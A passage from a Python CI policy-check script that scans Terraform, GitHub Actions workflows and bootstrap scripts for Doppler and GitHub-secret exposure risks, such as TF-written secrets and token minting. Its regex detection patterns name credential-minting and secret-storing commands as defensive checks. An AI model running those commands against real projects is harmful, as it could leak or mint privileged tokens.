        g7_code[(rel, m.group(1), m.group(2))] = sc[m.end():m.end() + len(b)]
g7_declared = {p for p in G7_PROJECTS
               if any(kind == "resource" and typ == "doppler_project"
                      and re.search(r'^\s*name\s*=\s*"%s"\s*(?:(?:#|//).*)?$' % re.escape(p), b, re.M)
                      for _r, kind, typ, nm, b in g7_blocks)}
# The tainted address set is derived from the declaring block, so a renamed label or an environment/config
# aliasing the project does not leave a reference the guard cannot see. One resolver, called with every G7
# project for G7c and with one project at a time for G7k, so both rows read the same membership.
def g7_resolve(projects):
    lit = re.compile(r'"(?:%s)"' % "|".join(re.escape(p) for p in projects))
    tainted = {"doppler_project.%s" % nm for _r, kind, typ, nm, b in g7_blocks
               if kind == "resource" and typ == "doppler_project"
               and re.search(r'^\s*name\s*=\s*"(?:%s)"\s*(?:(?:#|//).*)?$' % "|".join(re.escape(p) for p in projects), b, re.M)}
    while True:
        grown = set()
        for _r, kind, typ, nm, b in g7_blocks:
            addr = "doppler_%s.%s" % (typ[len("doppler_"):], nm)
            if kind == "resource" and typ in ("doppler_environment", "doppler_config") and addr not in tainted \
               and (lit.search(b) or (tainted and re.search(r"\b(?:%s)\b" % "|".join(re.escape(a) for a in tainted), b))):
                grown.add(addr)
        if not grown:
            return tainted
        tainted |= grown
g7_tainted = g7_resolve(G7_PROJECTS)
g7_addr = re.compile(r"\b(?:%s)\b" % "|".join(re.escape(a) for a in sorted(g7_tainted))) if g7_tainted else None
for rel, kind, typ, nm, b in g7_blocks:
    if not (G6_STATEFUL.match(typ) or G7_EXTRA.match(typ)):
        continue
    if G7_LIT.search(b) or (g7_addr and g7_addr.search(b)):
        g7_bad_c.append("%s %s %s.%s on the project" % (rel, kind, typ, nm))
        continue
    if not G6_STATEFUL.match(typ):
        continue
    pm = re.search(r"^\s*project\s*=\s*(.+?)\s*(?:(?:#|//).*)?$", b, re.M)
    if not pm or not G7_PLAIN_PROJECT.match(pm.group(1)):
        g7_bad_c.append("%s %s %s.%s project is not a literal or a Doppler resource reference" % (rel, kind, typ, nm))
# `.tf.json` is not read by tf_files (and terraform fmt ignores it): refuse any that names the
# project, AND refuse one that co-declares a github_* secret/variable resource type and the
# deploy-channel surface -- the G7c2 seed spelled in JSON, which no resource-block limb ever
# parses. That second hit lands in g7_bad_gha so the row whose prose describes the bypass is
# the one that reports it. G7_DC_SEED and G7_GHA_TEXT are defined here so this loop and the
# G7c2 limbs below share them; G7_GHA_TEXT is the text-search twin of the ^$-anchored G7_GHA.
# The `(?<![A-Za-z0-9])` lookbehind on deploy[-_]channel keeps `redeploy-channel` /
# `undeploy_channel` text inside a matching body out. `\b` would be wrong here: `_` is a
# word character, so `\b` would also exclude the idiomatic prefixed label
# `prd_deploy_channel`/`x_deploy_channel` (word-char before `deploy`), re-opening the
# sibling-file seed path. Excluding only alphanumerics keeps every prefixed label matching
# (`...deploy_channel...`, `"deploy-channel"`, `prd_deploy_channel`), and a
# `github_repository_environment` resource's own label is out of the seed limb's window
# anyway because that limb only reads bodies of G7_GHA-TYPE resources.
G7_DC_SEED = re.compile(r"(?<![A-Za-z0-9])deploy[-_]channel|DOPPLER_TOKEN_DEPLOY_CHANNEL", re.I)
G7_SSH_SEED = re.compile(r"(?<![A-Za-z0-9])ssh[-_]bridge|DOPPLER_TOKEN_SSH_BRIDGE", re.I)
G7_GHA_TEXT = re.compile(r"github_(?:actions|dependabot|codespaces)_\w*(?:secret|variable)")
g7_bad_gha = []
for r in sorted(tf_root_files):
    for f in sorted(os.listdir(os.path.join(REPO, r))):
        if not f.endswith(".tf.json"):
            continue
        body = open(os.path.join(REPO, r, f), encoding="utf-8", errors="replace").read()
        if any(p in body for p in G7_PROJECTS):
            g7_bad_c.append("%s/%s names a narrow D11 project" % (r, f))
        if G7_GHA_TEXT.search(body) and (G7_DC_SEED.search(body) or G7_SSH_SEED.search(body)):
            g7_bad_gha.append("%s/%s (a .tf.json co-declares a github_* secret/variable and a "
                              "narrow carrier surface)" % (r, f))
check("G7c: each narrow D11 project is declared (%s; #9294 adds the second, #13623 the third, #10582 the fourth) "
      "and no root declares a stateful doppler_* resource on any of them, through any alias of its "
      "project/environment/config (or one whose project cannot be shown to be another project) "
      "[%d .tf files, declared=%s, %d tainted addresses]"
      % (G7_NAMES, len(g6_tf), sorted(g7_declared), len(g7_tainted)),
      len(g6_tf) >= 1 and g7_declared == set(G7_PROJECTS) and not g7_bad_c, "tf=%d bad=%s" % (len(g6_tf), g7_bad_c[:5]))

# G7c2 (#9294 review round 1 + fix round, ADR-241 D11) -- two limbs around the same hazard:
# a TF-written GitHub secret lands its plaintext in Tier-A-readable state, or TF-seeds the
# env secret the tier move routes DOPPLER_TOKEN_DEPLOY_CHANNEL through (the settled decision
# puts it on the environment via `gh secret set --env`, never .tf).
#   narrow-file    a file that DECLARES a narrow D11 project is the carrier's own manifest:
#                  NO github_actions_* / github_dependabot_* / github_codespaces_* secret or
#                  variable resource may be declared there at ANY scope -- repo, environment,
#                  organization or user (the first draft named only the repo/environment
#                  spellings and left the `organization_` types unmatched; fix round 2 adds
#                  the codespaces family, whose plaintext_value is the same state/seed bypass).
#   seed-anywhere  in ANY scanned .tf file, a member of the same family whose body names the
#                  deploy-channel surface (the `deploy-channel` environment literal, a
#                  `...deploy_channel...` label reference, or DOPPLER_TOKEN_DEPLOY_CHANNEL)
#                  TF-seeds the env secret from a sibling file the narrow-file limb never
#                  inspects. This is deliberately NOT a blanket repo ban: repo-level
#                  `github_actions_secret` is the legitimate publication shape elsewhere
#                  (anthropic-ci-key.tf, cf-pages.tf, web-arm-write-token.tf).
# The `.tf.json` twin of the seed limb lives in the refusal loop above: the JSON spelling is
# the same bypass the block parser cannot see. G7_DC_SEED and g7_bad_gha are defined there so
# that loop feeds this row's bucket; G7_GHA stays here next to the limbs that match on it.
G7_GHA = re.compile(r"^github_(?:actions|dependabot|codespaces)_(?:(?:environment|organization|user)_)?(?:secret|variable)$")
g7_narrow_files = {rel for rel, kind, typ, _nm, b in g7_blocks
                   if kind == "resource" and typ == "doppler_project"
                   and re.search(r'^\s*name\s*=\s*"(?:%s)"\s*(?:(?:#|//).*)?$' % "|".join(G7_PROJECTS), b, re.M)}
g7_bad_gha += ["%s resource %s.%s (declared in a narrow-project file)" % (rel, typ, nm)
               for rel, kind, typ, nm, _b in g7_blocks
               if kind == "resource" and rel in g7_narrow_files and G7_GHA.match(typ)]
g7_bad_gha += ["%s resource %s.%s (references a narrow carrier surface)" % (rel, typ, nm)
               for rel, kind, typ, nm, b in g7_blocks
               if kind == "resource" and rel not in g7_narrow_files
               and G7_GHA.match(typ) and (G7_DC_SEED.search(b) or G7_SSH_SEED.search(b))]
check("G7c2: no .tf file declaring a narrow D11 project (%s) "
      "also declares a github_actions_* / github_dependabot_* / github_codespaces_* secret or "
      "variable resource at any scope (repo, environment, organization, user), no such resource "
      "in ANY scanned .tf file names a narrow carrier surface (deploy-channel / deploy_channel / "
      "DOPPLER_TOKEN_DEPLOY_CHANNEL / ssh-bridge / ssh_bridge / DOPPLER_TOKEN_SSH_BRIDGE), and no "
      ".tf.json co-declares the family type and that surface "
      "-- a TF-written secret lands in Tier-A-readable state and bypasses the operator mint "
      "[%d narrow files]" % (G7_NAMES, len(g7_narrow_files)),
      bool(g7_narrow_files) and not g7_bad_gha,
      "files=%s bad=%s" % (sorted(g7_narrow_files), g7_bad_gha[:5]))

G7_MINT = re.compile(r"\bdoppler\b[^\n]*?\b(?:configs[ \t]+tokens|service-tokens)\b[^\n]*?\bcreate\b")
G7_REST_MINT = re.compile(r"api\.doppler\.com/v3/configs/config/tokens")
g7_bad_d = []
for where, b in g6_bodies:
    for line in CONT.sub(" ", b).split("\n"):
        if re.match(r"\s*#", line):
            continue
        if G7_REST_MINT.search(line) and any(p in line for p in G7_PROJECTS):
            g7_bad_d.append(where)
        if G7_MINT.search(line):
            # a literal project (quoted or not, on either side of the verb), or a project the guard cannot name
            vals = re.findall(r"(?:^|\s)(?:-p|--project)(?:[= ]+|(?=\S))[\"']?([^\s\"']+)", line) \
                + re.findall(r"DOPPLER_PROJECT=[\"']?([^\s\"']+)", line)
            if any(p in line for p in G7_PROJECTS) or any(v.startswith("$") for v in vals):
                g7_bad_d.append(where)
# The bootstrap script that mints the read token is the one place a token is stored. It must store
# it only at ENVIRONMENT level: a repository-level secret is reachable from any branch's workflow. Scripts are
# found by their literal (archived ones included: archiving the spec directory must not retire the guard).
g7_scripts = [f for f in sorted(
                  glob.glob(os.path.join(REPO, "knowledge-base", "project", "specs", "**", "bootstrap.sh"), recursive=True)
                  + glob.glob(os.path.join(REPO, "apps", "web-platform", "infra", "scripts", "*-bootstrap.sh")))
              if any(p in open(f, encoding="utf-8", errors="replace").read() for p in G7_PROJECTS)]
G7_STORE = re.compile(r"\bgh\s+secret\s+set\b")
G7_ENV_OK = re.compile(r"(?:^|\s)(?:--env|-e)[ =]+[\"']?(?:infra-privileged|deploy-channel|inngest-cutover|ssh-bridge|web-platform-infra-apply|workspaces-luks-cutover|\$\{?GH_ENVIRONMENT\}?)[\"']?(?:\s|$)")
G7_OTHER_STORE = re.compile(r"\bsoleur_op_gh_secret_set\b|\bgh\s+variable\s+set\b|\bgh\s+api\b[^\n]*(?:-X|--method)[ =]+PUT\b[^\n]*(?:actions|dependabot)/secrets")
for f in g7_scripts:
    src = open(f, encoding="utf-8", errors="replace").read()
    rel = os.path.relpath(f, REPO)
    for i, line in enumerate(CONT.sub(" ", src).split("\n"), 1):
        code = re.sub(r"\s#.*$", "", line)  # a trailing comment is not an argument
        if re.match(r"\s*#", code):
            continue
        if G7_STORE.search(code) and not G7_ENV_OK.search(code):
            g7_bad_d.append("%s:%d gh secret set without --env <a Tier-B env>" % (rel, i))
        if G7_OTHER_STORE.search(code):
            g7_bad_d.append("%s:%d a store that is not an environment-level `gh secret set --env`" % (rel, i))
    if re.search(r"\$\{?GH_ENVIRONMENT\}?", src) and not re.search(r'^GH_ENVIRONMENT="(?:infra-privileged|deploy-channel|inngest-cutover|ssh-bridge|web-platform-infra-apply|workspaces-luks-cutover)"\s*$', src, re.M):
        g7_bad_d.append("%s: GH_ENVIRONMENT is not pinned to a Tier-B environment" % rel)
check("G7d: no workflow, action or reachable script mints a Doppler token on a narrow D11 project "
      "(%s; a quoted, variable or flag-first project included), "
      "and the bootstrap script stores it only with `gh secret set --env <Tier-B env>` "
      "[%d bootstrap script(s)]" % (G7_NAMES, len(g7_scripts)),
      not g7_bad_d and (len(g7_scripts) >= 1 or not CHECK_GIT), "scripts=%d bad=%s" % (len(g7_scripts), sorted(set(g7_bad_d))[:5]))

# G6e / G6m -- a Tier-B job's plan and its logs stay private. The saved plan carries every variable
# value in cleartext; TF_LOG trace output carries provisioner environments (SOLEUR_DOPPLER_TOKEN_B64).
g6_tb = [j for j in jobs if j.tier_b or g6_tier_b(j)]
g6_bad_e, g6_n_up = [], 0
for j in g6_tb:
    for s in j.steps:
        if not re.search(r"actions/upload-artifact\b", str(s.get("uses") or "")):
            continue
        g6_n_up += 1
        for pth in str((s.get("with") or {}).get("path") or "").split("\n"):
            pth = resolve(j, pth).strip()
            if pth and (re.search(r"tfplan|tfstate|\*", pth, re.I) or pth.rstrip("/") in tf_root_files):
                g6_bad_e.append("%s: %s" % (j.id, pth[:60]))
check("G6e: no Tier-B job uploads a saved plan, a state file, a terraform root or a glob as an artifact "
      "[%d upload steps in %d Tier-B jobs]" % (g6_n_up, len(g6_tb)), not g6_bad_e, g6_bad_e[:5])
g6_bad_m = []
for j in g6_tb:
    wenv = docs[j.rel][0].get("env") or {}
    keys = list(wenv) + list(j.body.get("env") or {}) + [k for s in j.steps for k in (s.get("env") or {})]
    if any(re.match(r"TF_LOG", str(k)) for k in keys):
        g6_bad_m.append("%s (env key)" % j.id)
    for s in j.steps:
        if re.search(r"(?<![\w$])TF_LOG\w*\s*=", g6_code(str(s.get("run") or ""))):
            g6_bad_m.append("%s (run body)" % j.id)
check("G6m: no Tier-B job sets TF_LOG (trace logs carry provisioner environments) [%d Tier-B jobs]" % len(g6_tb),
      not g6_bad_m, sorted(set(g6_bad_m))[:5])

# G6n -- no Doppler cross-project reference to the new project is written anywhere CI or a host
# renders from. Doppler may resolve such a reference, and then a `prd` writer could re-export the key
# into a branch-readable config. This is the static half; the live half is the operator bootstrap's
# xproj_ref_count (every `soleur` config, counted at R1 and again at R6), which replaced the
# dropped R0c scratch-project probe.
G6_XREF = re.compile(r"\$\$?\{\s*soleur-github-app\.")
g6_scan = [(rel, g6_code(t)) for rel, (_d, t) in sorted(docs.items())] + g6_tf + \
          [(w, g6_code(b)) for w, b in g6_bodies]
for base in [os.path.join(REPO, "apps", a, "infra") for a in
             (sorted(os.listdir(os.path.join(REPO, "apps"))) if os.path.isdir(os.path.join(REPO, "apps")) else [])]:
    if os.path.isdir(base):
        for f in sorted(os.listdir(base)):
            if f.endswith(".tmpl") or (f.startswith("cloud-init") and f.endswith(".yml")):
                g6_scan.append((os.path.relpath(os.path.join(base, f), REPO),
                                open(os.path.join(base, f), encoding="utf-8", errors="replace").read()))
g6_bad_n = sorted({rel for rel, t in g6_scan if G6_XREF.search(t)})
check("G6n: no workflow, action, reachable script, .tf, .tmpl or cloud-init file carries a Doppler "
      "reference `${soleur-github-app.` [%d files scanned]" % len(g6_scan), not g6_bad_n, g6_bad_n[:5])

# G7e -- no Doppler cross-project reference to a narrow D11 project (`${soleur-infra-app.prd.X}`,
# `${soleur-deploy-channel.prd.X}`): a reference resolves with the READER's permissions, which would copy
# the value into a project a branch-reachable token reads.
# The broad carrier joins this scan ONLY (#12158): G7c, G7d and G7k read G7_PROJECTS and hold narrow-project properties.
G7E_PROJECTS = G7_PROJECTS + ("soleur-infra-privileged",)
G7_XREF = re.compile(r"\$\$?\{\s*(?:%s)\." % "|".join(G7E_PROJECTS))
g7_bad_e = sorted({rel for rel, t in g6_scan if G7_XREF.search(t)})
check("G7e: no workflow, action, reachable script, .tf, .tmpl or cloud-init file carries a Doppler reference "
      "%s [%d files scanned]" % (" or ".join("`${%s.`" % p for p in G7E_PROJECTS), len(g6_scan)),
      not g7_bad_e, g7_bad_e[:5])

# G7k (#13623-A, ADR-241 D11) -- a narrow D11 project and its environment cannot be destroyed by a plan. Each
# G7 project, resolved ON ITS OWN by g7_resolve (so a renamed label or an environment alias stays a member), must
# resolve at least one doppler_project and at least one doppler_environment, and every such member must carry
# `prevent_destroy = true` inside its own `lifecycle` block (a whole-line comment is not HCL: g6_code drops it).
# Per-project PRESENCE, not a total count and not an exact set: a second, protected environment stays GREEN, and
# deleting one project's environment cannot hide behind another project's extra one. doppler_project,
# doppler_environment and (#13627 review) doppler_config are quantified over, read from scrubbed bodies (g7_scrub);
# an environment or config whose `project` is not plain is refused; a github_repository_environment is out of scope.
G7_LIFECYCLE_OPEN = re.compile(r'^[ \t]*lifecycle\s*\{', re.M)
G7_PREVENT = re.compile(r'^\s*prevent_destroy\s*=\s*true\s*(?:(?:#|//).*)?$', re.M)
g7_bad_k, g7_k_members = [], 0
# (#13627 review) An environment or config whose `project` is a variable, a local or a module output cannot
# be resolved to a project, so it could join a G7 project unseen: refused repo-wide (all are plain today).
for rel, kind, typ, nm, b in g7_blocks:
    if kind == "resource" and typ in ("doppler_environment", "doppler_config"):
        # The SCRUBBED body: a heredoc line `project = "x"` above the real one cannot answer for it.
        pm = re.search(r"^\s*project\s*=\s*(.+?)\s*(?:(?:#|//).*)?$", g7_code.get((rel, typ, nm), b), re.M)
        if not pm or not G7_PLAIN_PROJECT.match(pm.group(1)):
            g7_bad_k.append("%s %s.%s project is not a literal or a Doppler resource reference" % (rel, typ, nm))
# (#13719) G7k also covers soleur-github-app: built like the G7 projects and holding the only copy of the live
# runtime App key, but its shape differs from the narrow-D11 rows (G7c/G7d/G7e), so it joins G7k alone.
G7K_PROJECTS = G7_PROJECTS + ("soleur-github-app",)
for p in G7K_PROJECTS:
    p_res = g7_resolve((p,))
    p_mem = [(rel, typ, nm, b) for rel, kind, typ, nm, b in g7_blocks
             if kind == "resource" and typ in ("doppler_project", "doppler_environment", "doppler_config")
             and "%s.%s" % (typ, nm) in p_res]
    for need in ("doppler_project", "doppler_environment"):
        if not any(typ == need for _rel, typ, _nm, _b in p_mem):
            g7_bad_k.append("%s resolves no %s" % (p, need))
    for rel, typ, nm, b in p_mem:
        g7_k_members += 1
        cb = g7_code.get((rel, typ, nm), b)
        # A brace the scrub cannot see (a quote nested in `${...}`) would carry this body into the next
        # top-level block and borrow its lifecycle. A body holding a column-0 top-level keyword has done that.
        if re.search(r"^(?:resource|data|module|locals|variable|output|provider|terraform|import|moved|removed)\b", cb, re.M):
            g7_bad_k.append("%s %s.%s (%s) body runs into the next top-level block" % (rel, typ, nm, p))
            continue
        if not any(G7_PREVENT.search(lb) for _m, lb in block_bodies(cb, G7_LIFECYCLE_OPEN)):
            g7_bad_k.append("%s %s.%s (%s) has no lifecycle { prevent_destroy = true }" % (rel, typ, nm, p))
check("G7k: every narrow D11 project (%s) resolves at least one doppler_project and one doppler_environment, "
      "each resolved project/environment/config carries lifecycle { prevent_destroy = true }, and no environment "
      "or config names its project through a variable or local [%d members]" % (", ".join(G7K_PROJECTS), g7_k_members),
      not g7_bad_k, g7_bad_k[:5])

# G7f (#9321, ADR-241 D11) -- every call of the App-token composite is exactly ONE of two source shapes, and the
# composite itself offers nothing else:
#   narrow  no `doppler-project` input; `doppler-token` is secrets.DOPPLER_TOKEN_INFRA_APP (the release jobs and,
#           since #9454, the weekly digest job);
#   broad   `doppler-project: soleur-infra-privileged` and secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED, and only in
#           a job that also calls the infra-credentials loader (it already holds the whole Tier-B project).
# The composite's `doppler-project` default is the narrow project, its allow-list is exactly the two project
# literals, and it makes exactly two `doppler secrets get` calls (the App id and key, project from the validated
# variable, config prd); no command-position read of an App value exists anywhere else.
#
# POPULATION is derived, never listed: (a) every workflow-job step whose `uses` resolves to the composite, in the
# local `./.github/actions/<dir>`, the remote `owner/repo/.github/actions/<dir>@ref` and the `..`-spelled forms
# (the two non-canonical spellings are themselves refused, clause `spelling`), plus every composite action that
# wraps the composite in its own `runs.steps` (refused, clause `wrapper`); (b) the composite file the same
# resolution finds, parsed for the input default, the DOPPLER_SOURCE env mapping, the validation `case` literals
# and EVERY command-position `doppler secrets get|download` / `doppler run` in it (so a third read of ANOTHER name
# is seen, which the App-value regex of (c) cannot do); (c) every command-position `doppler secrets get` of an App
# value in any workflow or action `run:` body, so a second reader or a second composite cannot escape by living in
# a new file. Command position (cmd_sites) means a comment, an echo argument or a heredoc body is not a read. Token
# references match in the dotted and the whitespace spellings (the bracket spelling is refused repo-wide by G1e, and
# refused here as an unnamed token). Each failure carries a `[clause]` tag and the row detail lists the clauses that
# fired, so a red row says which clause caught it. "Release job" is a job that calls the composite and not the
# loader: a release job that later adds the loader escapes the broad-shape restriction; the per-suite
# no-broad-tier-b rows pin the two named jobs.
# The live tree has exactly four callers (a fifth is a deliberate, dated edit here); a fixture needs >= 1.
# 3 -> 4 (2026-10-11, #9454 item 4, ADR-285): weakness-miner.yml::open-pr, the third narrow-shape caller
# (the fourth overall; apply-github-infra.yml is the broad one). Unlike the two release jobs it
# authors the weekly digest PR as the App.
# 4 -> 5 (2026-12-03, #13445): scheduled-terraform-drift.yml::drift-check, the fourth narrow-shape caller
# (infra/github leg only, administration:read on soleur) for the read-only Actions event policy --check.
# 5 -> 4 (2026-12-04, #13457 / #13520): scheduled-terraform-drift.yml::drift-check no longer mints (its admin-scoped Actions event policy probe was removed; the CLA outcome check uses GITHUB_TOKEN with actions: read).
# 4 -> 5 (2026-12-12, #12867 J-b2, R13): jump-drain-keeper.yml::keep-drain, narrow-shape caller (contents:write, pull_requests:write on soleur) to run `gh pr update-branch` on the standby jump-drain PR while local.jump_holder == bastion.
G7F_COMP_REL = "actions/mint-infra-app-token/action.yml"
G7F_NARROW, G7F_BROAD = "soleur-infra-app", "soleur-infra-privileged"
G7F_NARROW_TOK, G7F_BROAD_TOK = "DOPPLER_TOKEN_INFRA_APP", "DOPPLER_TOKEN_INFRA_PRIVILEGED"
G7F_APP_READ = re.compile(r"\bdoppler\b[^\n]*?\bsecrets\s+get\b[^\n]*?\bGITHUB_INFRA_APP_(?:ID|PRIVATE_KEY)\b")
# `run` is anchored to the subcommand position (only whitespace-separated words, none of them a shell operator,
# between `doppler` and `run`), so the English word in `doppler --version ... || { echo "...run the install step"; }`
# is not a read, while a flag value that contains a space (`--token "$(cat f)" run`) still is.
G7F_ANY_READ = re.compile(r"\bdoppler\b(?:[^\n]*?\bsecrets\s+(?:get|download)\b|(?:\s+[^\s|&;<>]+)*?\s+run\b)")
G7F_SECRET = re.compile(r"^\$\{\{\s*secrets\s*\.\s*([A-Za-z0-9_]+)\s*\}\}$", re.I)
G7F_LOADER = re.compile(r"^\./\.github/actions/infra-credentials/?$")
G7F_CANON = re.compile(r"^\./\.github/actions/mint-infra-app-token/?$")
def g7f_target(uses):
    """The `.github`-relative path a `uses` string names, or None: the local `./.github/...` form, the remote
    `owner/repo/.github/...@ref` form, and a `..`-spelled path all normalise to the same target."""
    u = str(uses or "").strip().split("@", 1)[0]
    if u.startswith("./"):
        pth = u[2:]
    else:
        rm = re.match(r"^[^/\s]+/[^/\s]+/(\.github/.*)$", u)
        if not rm:
            return None
        pth = rm.group(1)
    pth = posixpath.normpath(pth)
    return pth[len(".github/"):] if pth.startswith(".github/") else None
def g7f_is_comp(uses):
    t = g7f_target(uses)
    return t is not None and (t + "/action.yml" == G7F_COMP_REL or t == G7F_COMP_REL)
g7f_bad, g7f_callers = [], []
# Every failure is tagged with the clause that fired, so a red row names its cause and the mutation rows can
# pin ONE clause each (a mutant two clauses both catch hides a clause that was deleted).
def g7f_fail(tag, msg):
    g7f_bad.append("[%s] %s" % (tag, msg))
for rel, (doc, text) in sorted(docs.items()):
    # (iii) a composite that wraps the mint composite: the token/project pairing cannot be proven statically
    # through an `inputs.*` pass-through, so a wrapper is refused outright (the composite itself is exempt).
    runs_ = doc.get("runs")
    if rel != G7F_COMP_REL and isinstance(runs_, dict):
        for st in (runs_.get("steps") or []):
            if isinstance(st, dict) and g7f_is_comp(st.get("uses")):
                g7f_fail("wrapper", "%s wraps the mint composite inside another composite action" % rel)
    for jn, jb in (doc.get("jobs") or {}).items():
        if not isinstance(jb, dict):
            continue
        steps_ = [st for st in (jb.get("steps") or []) if isinstance(st, dict)]
        has_loader = any(G7F_LOADER.match(str(st.get("uses") or "")) for st in steps_)
        for st in steps_:
            if not g7f_is_comp(st.get("uses")):
                continue
            who = "%s::%s" % (rel, jn)
            g7f_callers.append(who)
            # (i)/(ii) the remote and `..` spellings name the same composite but escape every other census
            # mapping (`./.github/actions/<dir>`); only the one local spelling is admitted.
            if not G7F_CANON.match(str(st.get("uses") or "")):
                g7f_fail("spelling", "%s names the composite as %r, not ./.github/actions/mint-infra-app-token" % (who, st.get("uses")))
            w = st.get("with") or {}
            tm = G7F_SECRET.match(str(w.get("doppler-token", "")).strip())
            tok = tm.group(1).upper() if tm else None   # secret names are case-insensitive at GitHub
            if "doppler-project" not in w:
                if tok != G7F_NARROW_TOK:
                    g7f_fail("caller-shape", "%s: no doppler-project (narrow source) but doppler-token is %r, not secrets.%s" % (who, w.get("doppler-token"), G7F_NARROW_TOK))
            elif str(w.get("doppler-project")) == G7F_BROAD:
                if tok != G7F_BROAD_TOK:
                    g7f_fail("caller-shape", "%s: doppler-project %s but doppler-token is %r, not secrets.%s" % (who, G7F_BROAD, w.get("doppler-token"), G7F_BROAD_TOK))
                if not has_loader:
                    g7f_fail("loader", "%s: the broad source in a job that does not call the infra-credentials loader" % who)
            else:
                g7f_fail("caller-shape", "%s: doppler-project %r is neither absent nor %s" % (who, w.get("doppler-project"), G7F_BROAD))
g7f_comp = docs.get(G7F_COMP_REL)
if g7f_comp is None:
    g7f_fail("composite-missing", "the composite %s was not found" % G7F_COMP_REL)
else:
    cdoc = g7f_comp[0]
    dflt = (((cdoc.get("inputs") or {}).get("doppler-project")) or {}).get("default")
    if dflt != G7F_NARROW:
        g7f_fail("default", "composite doppler-project default is %r, not %s" % (dflt, G7F_NARROW))
    # the env mapping that feeds every read: DOPPLER_SOURCE is the validated input and nothing else
    csrc = [(st.get("env") or {}).get("DOPPLER_SOURCE") for st in ((cdoc.get("runs") or {}).get("steps") or [])
            if isinstance(st, dict) and "DOPPLER_SOURCE" in (st.get("env") or {})]
    if csrc != ["${{ inputs.doppler-project }}"]:
        g7f_fail("env-map", "composite DOPPLER_SOURCE env is %r, not exactly one ${{ inputs.doppler-project }}" % (csrc,))
    cbody = "\n".join(str(b) for b in step_bodies(cdoc))
    allowed = set()
    for alts in re.findall(r"^\s*([A-Za-z0-9_-]+(?:\|[A-Za-z0-9_-]+)*)\)\s*:\s*;;", cbody, re.M):
        allowed |= set(alts.split("|"))
    if allowed != {G7F_NARROW, G7F_BROAD}:
        g7f_fail("allow-list", "composite allow-list is %s, not exactly {%s, %s}" % (sorted(allowed), G7F_NARROW, G7F_BROAD))
    csites = [line for line, _m in cmd_sites(cbody, G7F_ANY_READ)]
    cnames = sorted(re.findall(r"\bsecrets\s+get\s+(?:\S+\s+)*?(GITHUB_INFRA_APP_(?:ID|PRIVATE_KEY))\b", " ".join(csites)))
    if len(csites) != 2 or cnames != ["GITHUB_INFRA_APP_ID", "GITHUB_INFRA_APP_PRIVATE_KEY"]:
        g7f_fail("read-count", "composite makes %d Doppler read/run call(s) naming %s, not exactly the two App-value reads" % (len(csites), cnames))
    for line in csites:
        if not (re.search(r'--project\s+"\$DOPPLER_SOURCE"', line) and re.search(r"--config\s+prd\b", line)):
            g7f_fail("read-argv", "composite read without --project \"$DOPPLER_SOURCE\" --config prd: %s" % line.strip()[:80])
for rel, (doc, text) in sorted(docs.items()):
    if rel == G7F_COMP_REL:
        continue
    for _job, body in step_sites(doc):
        if any(True for _l, _m in cmd_sites(body, G7F_APP_READ)):
            g7f_fail("outside-read", "%s reads an App value with doppler secrets get outside the composite" % rel)
# 2026-12-12 (#14052, ADR-347): 5th caller added — workflows/scheduled-provider-skills-sync.yml::open-pr
# (narrow soleur-infra-app token in environment: infra-privileged; isolated from unprivileged check job).
# 2026-12-12 (#12867 J-b2, R13): 6th caller added — workflows/jump-drain-keeper.yml::keep
# (narrow soleur-infra-app token in environment: infra-privileged; updates J-c branch only).
g7f_n = len(g7f_callers)
if CHECK_GIT and g7f_n != 6:
    g7f_fail("caller-count", "%d callers, the live tree has exactly 6 (a seventh is a deliberate, dated edit here)" % g7f_n)
elif g7f_n < 1:
    g7f_fail("caller-count", "no caller of the composite was scanned")
check("G7f: every mint-infra-app-token call is the narrow shape (no doppler-project, secrets.%s) or the loader-job broad "
      "shape (doppler-project %s, secrets.%s), the composite defaults to %s with a two-literal allow-list and exactly "
      "two pinned reads, and no other workflow or action run body reads an App value [%d callers, composite %s]"
      % (G7F_NARROW_TOK, G7F_BROAD, G7F_BROAD_TOK, G7F_NARROW, g7f_n, "found" if g7f_comp is not None else "missing"),
      not g7f_bad,
      "clauses=%s callers=%s bad=%s" % (sorted({b[1:b.index("]")] for b in g7f_bad}), sorted(g7f_callers), sorted(set(g7f_bad))[:4]))

# G7i (#9294, ADR-241 D11) -- the infra-credentials loader's NARROW arm, one clause per property:
#   allow-list       `doppler-project` admits exactly {soleur-infra-privileged, soleur-deploy-channel}
#                    plus a `*` arm that exits non-zero, so an attacker-chosen or typo'd project name
#                    is refused before any Doppler call;
#   empty-token      the narrow arm's first act is `-z "${DP_DEPLOY_CHANNEL:-}"` -> the shared
#                    no_credential_source verdict and `exit 1`, BEFORE the download line;
#   no-download      the arm makes a `doppler secrets download` at all;
#   read-shape       that read names `-p soleur-deploy-channel -c prd` explicitly;
#   argv-totality    EVERY `doppler` invocation inside the arm names
#                    `-p soleur-deploy-channel -c prd` -- a second call pointed at another project
#                    or config is a reach the presence check alone would never see. The site
#                    regex is `doppler` + whitespace, ANY subcommand: a verb-less
#                    `doppler secrets -p <other> -c <other>` is still a real read the old
#                    verb-anchored pattern never counted. The `doppler-project` /
#                    `doppler-token-*` input names cannot false-match -- a hyphen is not
#                    whitespace, and cmd_sites' command-position plus print/echo carve-outs
#                    keep prose and printed instructions out. DOCUMENTED RESIDUAL:
#                    wrapper-prefixed invocations (`env`, `command`, `exec`, `nice`, `time`,
#                    `sudo` ahead of `doppler`), a quoted or escaped `doppler` token, an
#                    interpreter-fed heredoc body, env-name indirection (`environment = var.x`)
#                    and the long-flag `--project`/`--config` spellings are all out of window
#                    -- the last two fail CLOSED (a false-red on a compliant call is the safe
#                    direction); the wrappers, quoting and heredoc bodies fail open and stay a
#                    residual of the census spelling;
#   no-prd_terraform the arm names no prd_terraform at all -- a read there is the reach the
#                    move removes;
#   arm-totality     the arm keeps its terminal `emit source "tier_b_deploy_channel"`. The
#                    extractor counts line-initial `if`/`fi`, so a `fi` inside a heredoc or a
#                    multi-line string mid-arm would truncate the arm silently and blind the
#                    limbs above -- the arm is ours and carries the invariant that it contains
#                    NO line-initial `if`/`fi` inside strings or heredocs; this clause is what
#                    fails LOUD if that invariant is ever violated.
# The loader's own suite (infra-credentials.test.sh rows dc1-dc9) drives these behaviourally; this row
# pins the STRUCTURE so a refactor cannot drop a limb silently. `if`/`fi` depth counting delimits the
# arm; comments are stripped first, so a mention in prose cannot satisfy or trip a clause.
G7I_DOPPLER = re.compile(r"\bdoppler\s")
g7i_bad = []
_ld2 = docs.get(LOADER_REL)
if _ld2 is None:
    g7i_bad.append("[composite-missing] the loader %s was not found" % LOADER_REL)
else:
    _ldc = "\n".join(l for l in "\n".join(step_bodies(_ld2[0])).split("\n")
